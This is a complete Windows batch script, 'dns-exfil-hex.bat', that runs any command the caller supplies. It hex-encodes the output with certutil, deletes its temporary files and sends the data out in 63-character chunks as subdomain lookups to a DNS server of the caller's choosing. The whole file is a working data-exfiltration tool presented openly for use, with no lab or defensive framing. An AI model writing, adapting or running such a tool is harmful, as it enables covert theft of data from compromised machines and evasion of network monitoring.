:: Copyright (c) 2023 LazyTitan
@echo off
setlocal EnableDelayedExpansion

:: --- Argument check ---
set "error=false"
if "%~1"=="" set "error=true"
if "%~2"=="" set "error=true"

if "!error!"=="true" (
    echo Usage: dns-exfil-hex.bat ^<dns-server^> "command"
    exit /b 1
)

:: --- Start exfiltration ---
call :exfiltrate "%~2" "%~1"

endlocal
exit /b 0

:: ---------------------------
:: Send data via DNS
:: %1 = payload (hex string)
:: %2 = DNS server
:send
setlocal EnableDelayedExpansion
set "data=%~1"
set /a count=0

:send_loop
set "chunk=!data:~%count%,63!"
if "!chunk!" NEQ "" (
    echo Sending chunk: !chunk!
    nslookup -retry=1 -timeout=2 -type=a !chunk!.%~2 >nul 2>&1
    timeout /t 1 /nobreak >nul
    set /a count+=63
    goto :send_loop
)
endlocal
exit /b 0

:: ---------------------------
:: Exfiltrate command output
:: %1 = command to run
:: %2 = DNS server
:exfiltrate
setlocal EnableDelayedExpansion

set "enc=dns_exfil_enc.txt"
set "dec=dns_exfil_dec.txt"
set "payload="

:: Run the command safely and capture output
cmd /c %~1 > "%dec%" 2>&1

:: Hex encode the output (Format 12 = hex only, no addresses/ASCII)
certutil -f -encodehex "%dec%" "%enc%" 12 >nul 2>&1
del /f /q "%dec%" >nul 2>&1

if not exist "%enc%" (
    echo [!] Error: Cannot encode the output
    exit /b 1
)

:: Build DNS-safe payload - Read the file and strip spaces/newlines
for /f "delims=" %%a in ('type "%enc%"') do (
    set "line=%%a"
    set "line=!line: =!"
    set "payload=!payload!!line!"
)
del /f /q "%enc%" >nul 2>&1

:: Send the payload
if defined payload (
    call :send "!payload!" "%~2"
) else (
    echo [!] Error: Payload is empty
)

endlocal
exit /b 0
